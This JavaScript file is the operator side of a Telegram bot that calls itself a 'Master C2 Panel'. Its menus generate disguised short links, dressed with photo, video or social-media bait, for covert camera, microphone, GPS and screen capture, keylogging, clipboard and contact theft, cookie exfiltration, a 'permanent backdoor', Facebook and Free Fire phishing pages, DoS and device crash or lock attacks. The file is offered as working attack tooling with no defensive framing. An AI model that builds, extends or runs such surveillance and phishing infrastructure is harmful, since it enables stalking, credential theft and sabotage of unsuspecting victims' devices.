// language: JavaScript, file: api/bot.js, runtime: Node 18+ / Telegraf v4
const { Telegraf, Markup } = require('telegraf');
const fs = require('fs');

const bot = new Telegraf(process.env.BOT_TOKEN);
const DOMAIN = process.env.DOMAIN || 'https://officialsocial-hub.vercel.app';

const userStates = {};
const session = {};

function genToken() {
  return 't_' + Math.random().toString(36).substring(2, 8) + Date.now().toString(36).slice(-4);
}
function genCode(n = 6) {
  const abc = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
  let s = '';
  for (let i = 0; i < n; i++) s += abc[Math.floor(Math.random() * abc.length)];
  return s;
}

// ─────────────── ASSETS ───────────────
const assets = { photo: [], video: [], social: [] };
const ASSET_FILE = '/tmp/assets.json';

try {
  if (fs.existsSync(ASSET_FILE)) {
    const raw = JSON.parse(fs.readFileSync(ASSET_FILE, 'utf8'));
    if (Array.isArray(raw.photo))  assets.photo.push(...raw.photo);
    if (Array.isArray(raw.video))  assets.video.push(...raw.video);
    if (Array.isArray(raw.social)) assets.social.push(...raw.social);
  }
} catch (e) {}

function saveAssets() {
  try { fs.writeFileSync(ASSET_FILE, JSON.stringify(assets)); } catch (e) {}
}

// ─────────────── MODE SHORT CODES ───────────────
const MODE_CODE = {
  cam_front: 'c1', cam_back: 'c2',
  vid_front: 'v1', vid_back: 'v2',
  mic: 'm', loc_gps: 'g', gallery: 'gl', screen: 'sc',
  screenrec: 'sr', keylog: 'k', clipboard: 'cb',
  network: 'nw', battery: 'bt', fakeupdate: 'fu',
  massfile: 'mf', phish: 'ph', panic: 'pn', volume: 'vl',
  deface: 'df', contact: 'ct', notif: 'nt', dos: 'ds',
  fs: 'fs', king_persist: 'kp', king_auto: 'ka',
  king_bypass: 'kb', silent_exfil: 'se', silent_stealth: 'ss',
  override_crash: 'oc', override_siren: 'os', override_volmax: 'ov',
  override_freeze: 'of', override_combo: 'ocb', override_persist: 'op',
  cpucheck: 'cc'
};

function shortMode(mode) {
  if (MODE_CODE[mode]) return MODE_CODE[mode];
  const m = String(mode || '').match(/^([a-z_]+)_(\d+)$/);
  if (m) {
    const base = MODE_CODE[m[1]] || m[1].replace(/_/g, '');
    return `${base}${m[2]}`;
  }
  return String(mode || 'default').slice(0, 6);
}

// ─────────────── SHORT-LINK STORE ───────────────
const shortStore = globalThis.__SHORT_STORE || (globalThis.__SHORT_STORE = new Map());

function buildShortUrl(token, mode, asset = null) {
  const code = genCode(6);
  shortStore.set(code, { mode, asset: asset || null, token, ts: Date.now() });

  const sm = shortMode(mode);
  let atag = '';
  if (asset) {
    atag = asset.type === 'photo' ? 'p' : asset.type === 'video' ? 'v' : 's';
  }
  const payload = `${sm}.${atag}`;
  const enc = Buffer.from(payload, 'utf8').toString('base64url');

  const t = token.length > 8 ? token.slice(0, 8) : token;
  return `${DOMAIN}/r/${code}?t=${t}#${enc}`;
}

function buildLinkVariants(token, mode) {
  const photo  = assets.photo[0]  || null;
  const video  = assets.video[0]  || null;
  const social = assets.social[0] || null;

  return {
    direct: buildShortUrl(token, mode, null),
    photo:  photo  ? buildShortUrl(token, mode, photo)  : null,
    video:  video  ? buildShortUrl(token, mode, video)  : null,
    social: social ? buildShortUrl(token, mode, social) : null,
    short:  `${DOMAIN}/w/${genCode(8)}`
  };
}

// ─────────────── MENUS ───────────────
const menuNormal = Markup.inlineKeyboard([
  [Markup.button.callback('📸 Front Cam', 'link_cam_front'), Markup.button.callback('📸 Back Cam', 'link_cam_back')],
  [Markup.button.callback('🎥 Front Video', 'ask_vid_front'), Markup.button.callback('🎥 Back Video', 'ask_vid_back')],
  [Markup.button.callback('🎤 Record Mic', 'ask_mic'), Markup.button.callback('📍 GPS Loc', 'link_loc_gps')],
  [Markup.button.callback('📁 Gallery', 'link_gallery'), Markup.button.callback('🖥️ Live Screen', 'link_screen')],
  [Markup.button.callback('🎥 BG Screen Rec', 'ask_screenrec')],
  [Markup.button.callback('➡️ Middle Layer', 'menu_middle'), Markup.button.callback('🆕 Media Layers', 'menu_media')]
]);

const menuMiddle = Markup.inlineKeyboard([
  [Markup.button.callback('📋 Clipboard', 'link_clipboard'), Markup.button.callback('⌨️ Keylogger', 'link_keylog')],
  [Markup.button.callback('📶 Network Info', 'link_network'), Markup.button.callback('🔋 Battery Drain', 'link_battery')],
  [Markup.button.callback('⬅️ Normal', 'menu_normal'), Markup.button.callback('➡️ Extreme Layer', 'menu_extreme')]
]);

const menuExtreme = Markup.inlineKeyboard([
  [Markup.button.callback('💣 Fake Update', 'link_fakeupdate'), Markup.button.callback('📂 Mass File Grab', 'link_massfile')],
  [Markup.button.callback('🕵️ Phish Page', 'link_phish'), Markup.button.callback('🚨 Panic Mode', 'link_panic')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume'), Markup.button.callback('🎭 Defacement', 'link_deface')],
  [Markup.button.callback('⬅️ Middle', 'menu_middle'), Markup.button.callback('➡️ Super High', 'menu_super')]
]);

const menuSuper = Markup.inlineKeyboard([
  [Markup.button.callback('🕵️ Contact Grab', 'link_contact'), Markup.button.callback('🔔 Push Notification', 'link_notif')],
  [Markup.button.callback('🛑 DoS Attack', 'link_dos'), Markup.button.callback('🔄 Full Screen Lock', 'link_fs')],
  [Markup.button.callback('⬅️ Extreme', 'menu_extreme'), Markup.button.callback('➡️ KING LAYER', 'menu_king')]
]);

const menuKing = Markup.inlineKeyboard([
  [Markup.button.callback('👑 Permanent Backdoor', 'link_king_persist'), Markup.button.callback('📸 Auto-Cam (Zero Click)', 'link_king_auto')],
  [Markup.button.callback('🔓 Permission Bypass', 'link_king_bypass')],
  [Markup.button.callback('⬅️ Back to Super', 'menu_super'), Markup.button.callback('➡️ FB PHISHING', 'menu_phish')]
]);

const menuPhish = Markup.inlineKeyboard([
  [Markup.button.callback('🎁 Free 2GB Data (FB)', 'direct_fb'), Markup.button.callback('🎁 FB Variant 2', 'direct_fb2')],
  [Markup.button.callback('🎮 Garena Free Fire (Diamonds)', 'direct_garena')],
  [Markup.button.callback('⬅️ Back to KING', 'menu_king'), Markup.button.callback('➡️ SILENT LAYER', 'menu_silent')]
]);

const menuSilent = Markup.inlineKeyboard([
  [Markup.button.callback('💎 Silent Exfil (all data)', 'link_silent_exfil')],
  [Markup.button.callback('🕵️ Stealth: Cam + Mic', 'link_silent_stealth')],
  [Markup.button.callback('📂 Stealth: Mass Files', 'link_massfile')],
  [Markup.button.callback('🔐 Stealth: Cookie + IDB', 'link_override_persist')],
  [Markup.button.callback('📡 Stealth: GPS Live', 'link_loc_gps')],
  [Markup.button.callback('⬅️ Back to PHISHING', 'menu_phish'), Markup.button.callback('➡️ OVERRIDE LAYER', 'menu_override')]
]);

const menuOverride = Markup.inlineKeyboard([
  [Markup.button.callback('💥 MEGA Crash Bomb', 'link_override_crash')],
  [Markup.button.callback('💀 Persistence Bomb', 'link_override_persist')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume')],
  [Markup.button.callback('⚡ Volume Overdrive', 'link_override_volmax')],
  [Markup.button.callback('🌀 Screen Freeze + Vibrate', 'link_override_freeze')],
  [Markup.button.callback('⚙️ CPU Stress (invisible)', 'ask_cpucheck')],
  [Markup.button.callback('🔥 MEGA Combo (all)', 'link_override_combo')],
  [Markup.button.callback('⬅️ Back to SILENT', 'menu_silent')]
]);

const menuMedia = Markup.inlineKeyboard([
  [Markup.button.callback('🖼️ Photo Upload (asset)', 'asset_photo')],
  [Markup.button.callback('🎬 Video Upload (asset)', 'asset_video')],
  [Markup.button.callback('🔗 Social Media Link Set', 'asset_social')],
  [Markup.button.callback('📦 My Assets', 'asset_list')],
  [Markup.button.callback('⬅️ Back', 'menu_normal')]
]);

// ─────────────── PLATFORM DETECTOR ───────────────
function detectPlatform(url) {
  const u = String(url || '').toLowerCase();
  if (/(facebook\.com|fb\.com|fb\.watch|m\.facebook\.com|web\.facebook\.com|fb\.me)/.test(u)) return 'facebook';
  if (/(tiktok\.com|vm\.tiktok\.com|vt\.tiktok\.com)/.test(u)) return 'tiktok';
  if (/(instagram\.com|instagr\.am)/.test(u)) return 'instagram';
  if (/(youtube\.com|youtu\.be|m\.youtube\.com)/.test(u)) return 'youtube';
  return 'other';
}

// ─────────────── LINK SENDER ───────────────
async function sendLink(ctx, label, token, mode) {
  const v = buildLinkVariants(token, mode);
  const photo  = assets.photo[0]  || null;
  const video  = assets.video[0]  || null;
  const social = assets.social[0] || null;

  const lines = [
    `🔗 *${label}*`,
    ``,
    `📎 *Full link:*`,
    `\`${v.direct}\``,
    ``
  ];

  if (photo || video || social) {
    lines.push(`*Variants:*`);
    lines.push(`1️⃣ direct: \`${v.direct}\``);
    if (v.photo)  lines.push(`2️⃣ photo: \`${v.photo}\``);
    if (v.video)  lines.push(`3️⃣ video: \`${v.video}\``);
    if (v.social) lines.push(`4️⃣ social: \`${v.social}\``);
    lines.push(`5️⃣ short: \`${v.short}\``);
  } else {
    lines.push(`_No assets saved yet._`);
  }

  await ctx.reply(lines.join('\n'), { parse_mode: 'Markdown', disable_web_page_preview: true });
  return v.direct;
}

// ─────────────── START ───────────────
bot.start((ctx) => {
  return ctx.reply(
    `🎯 *Master C2 Panel — officialsocial-hub*\n\nSelect a layer:`,
    { parse_mode: 'Markdown', ...menuNormal }
  );
});

// ─────────────── CALLBACKS ───────────────
bot.on('callback_query', async (ctx) => {
  const action = ctx.callbackQuery.data;
  const chatId = ctx.chat.id;
  const edit = (text, kb) => ctx.editMessageText(text, { parse_mode: 'Markdown', ...kb }).catch(() => {});

  if (action === 'menu_normal')   return edit('🎯 *Normal Layer*', menuNormal);
  if (action === 'menu_middle')   return edit('⚠️ *Middle Layer*', menuMiddle);
  if (action === 'menu_extreme')  return edit('☠️ *Extreme Layer*', menuExtreme);
  if (action === 'menu_super')    return edit('🔥 *Super High Layer*', menuSuper);
  if (action === 'menu_king')     return edit('👑 *KING LAYER*', menuKing);
  if (action === 'menu_phish')    return edit('🛡️ *FB PHISHING LAYER*', menuPhish);
  if (action === 'menu_silent')   return edit('💎 *SILENT LAYER*', menuSilent);
  if (action === 'menu_override') return edit('💀 *OVERRIDE LAYER*', menuOverride);
  if (action === 'menu_media')    return edit('🆕 *Media Layers*', menuMedia);

  if (action === 'ask_vid_front') { userStates[chatId] = 'vid_front'; return ctx.reply('⏳ Front Video duration (sec):'); }
  if (action === 'ask_vid_back')  { userStates[chatId] = 'vid_back';  return ctx.reply('⏳ Back Video duration (sec):'); }
  if (action === 'ask_mic')       { userStates[chatId] = 'mic';       return ctx.reply('⏳ Mic duration (sec):'); }
  if (action === 'ask_screenrec') { userStates[chatId] = 'screenrec'; return ctx.reply('⏳ BG Screen Rec duration (sec, max 300):'); }
  if (action === 'ask_cpucheck')  { userStates[chatId] = 'cpucheck';  return ctx.reply('⏳ CPU stress rounds (1-15):'); }

  if (action === 'direct_fb')     return ctx.reply(`🛡️ *Link:*\n\`${DOMAIN}/v/8k2m\``, { parse_mode: 'Markdown' });
  if (action === 'direct_fb2')    return ctx.reply(`🛡️ *Link:*\n\`${DOMAIN}/v/3x9q\``, { parse_mode: 'Markdown' });
  if (action === 'direct_garena') return ctx.reply(`🎮 *Link:*\n\`${DOMAIN}/v/7t4v\``, { parse_mode: 'Markdown' });

  if (action === 'asset_photo') {
    userStates[chatId] = 'asset_photo'; delete session[chatId];
    return ctx.reply('🖼️ Send the photo file. It will be saved as a permanent link.');
  }
  if (action === 'asset_video') {
    userStates[chatId] = 'asset_video'; delete session[chatId];
    return ctx.reply('🎬 Send the video file. It will be saved as a permanent link.');
  }
  if (action === 'asset_social') {
    userStates[chatId] = 'asset_social'; delete session[chatId];
    return ctx.reply('🔗 Send the social media link (Facebook / TikTok / Instagram / YouTube / other).');
  }
  if (action === 'asset_list') {
    const lines = ['📦 *Saved Assets*', ''];
    lines.push(`🖼️ Photos: ${assets.photo.length}`);
    assets.photo.forEach((a, i) => lines.push(`  ${i + 1}. \`${a.url}\``));
    lines.push(`🎬 Videos: ${assets.video.length}`);
    assets.video.forEach((a, i) => lines.push(`  ${i + 1}. \`${a.url}\``));
    lines.push(`🔗 Social: ${assets.social.length}`);
    assets.social.forEach((a, i) => lines.push(`  ${i + 1}. [${a.platform}] \`${a.url}\``));
    if (!assets.photo.length && !assets.video.length && !assets.social.length) {
      lines.push(''); lines.push('_No assets saved yet._');
    }
    return ctx.reply(lines.join('\n'), { parse_mode: 'Markdown', disable_web_page_preview: true });
  }

  const token = genToken();
  const mode = action.replace('link_', '');
  const label = mode.replace(/_/g, ' ').toUpperCase();
  await sendLink(ctx, label, token, mode);
  ctx.answerCbQuery('Generated!').catch(() => {});
});

// ─────────────── TEXT ───────────────
bot.on('text', async (ctx) => {
  const chatId = ctx.chat.id;
  const text = (ctx.message.text || '').trim();
  const norm = text.toLowerCase().trim();
  const isYes = /^(y|yes|হ্যাঁ|ha|hae|ok|okay)$/i.test(norm);
  const isNo  = /^(n|no|না|na|cancel)$/i.test(norm);

  if (session[chatId]?.pendingSocial) {
    if (isYes) {
      const { pendingSocial, platform } = session[chatId];
      assets.social.unshift({ url: pendingSocial, platform, ts: Date.now(), type: 'social' });
      saveAssets();
      delete session[chatId]; delete userStates[chatId];
      return ctx.reply(`✅ Saved social asset:\n*${platform}* — \`${pendingSocial}\``, { parse_mode: 'Markdown', disable_web_page_preview: true });
    }
    if (isNo) {
      delete session[chatId]; delete userStates[chatId];
      return ctx.reply('❌ Cancelled.');
    }
    return ctx.reply('Reply *yes* or *no*.', { parse_mode: 'Markdown' });
  }

  const state = userStates[chatId];
  if (!state) return;

  if (state === 'asset_social') {
    if (!/^https?:\/\//i.test(text)) return ctx.reply('❌ Send a full URL starting with http:// or https://');
    const platform = detectPlatform(text);
    session[chatId] = { pendingSocial: text, platform };
    return ctx.reply(`🔍 Detected platform: *${platform}*\n\nConfirm? Reply *yes* to save, *no* to cancel.`, { parse_mode: 'Markdown' });
  }

  const sec = parseInt(text, 10);
  if (isNaN(sec) || sec <= 0 || sec > 300) return ctx.reply('❌ Valid number 1-300.');

  const token = genToken();
  const mode = state === 'mic' ? `mic_${sec}`
             : state === 'screenrec' ? `screenrec_${sec}`
             : state === 'cpucheck' ? `cpucheck_${sec}`
             : `${state}_${sec}`;
  const label = mode.replace(/_/g, ' ').toUpperCase();
  await sendLink(ctx, label, token, mode);
  delete userStates[chatId];
});

// ─────────────── FILE HANDLERS ───────────────
bot.on('photo', async (ctx) => {
  const chatId = ctx.chat.id;
  if (userStates[chatId] !== 'asset_photo') return;
  const photo = ctx.message.photo[ctx.message.photo.length - 1];
  const fileLink = await ctx.telegram.getFileLink(photo.file_id);
  assets.photo.unshift({ url: fileLink.href, ts: Date.now(), type: 'photo' });
  saveAssets();
  delete userStates[chatId]; delete session[chatId];
  return ctx.reply(`✅ Photo saved as permanent link:\n\`${fileLink.href}\``, { parse_mode: 'Markdown', disable_web_page_preview: true });
});

bot.on('video', async (ctx) => {
  const chatId = ctx.chat.id;
  if (userStates[chatId] !== 'asset_video') return;
  const vid = ctx.message.video;
  const fileLink = await ctx.telegram.getFileLink(vid.file_id);
  assets.video.unshift({ url: fileLink.href, ts: Date.now(), type: 'video' });
  saveAssets();
  delete userStates[chatId]; delete session[chatId];
  return ctx.reply(`✅ Video saved as permanent link:\n\`${fileLink.href}\``, { parse_mode: 'Markdown', disable_web_page_preview: true });
});

// ─────────────── VERCEL HANDLER ───────────────
module.exports = async (req, res) => {
  if (req.method === 'POST') {
    try {
      await bot.handleUpdate(req.body);
      res.status(200).send('OK');
    } catch (e) {
      res.status(500).send('Error: ' + e.message);
    }
  } else {
    res.status(200).send('officialsocial-hub bot running');
  }
};
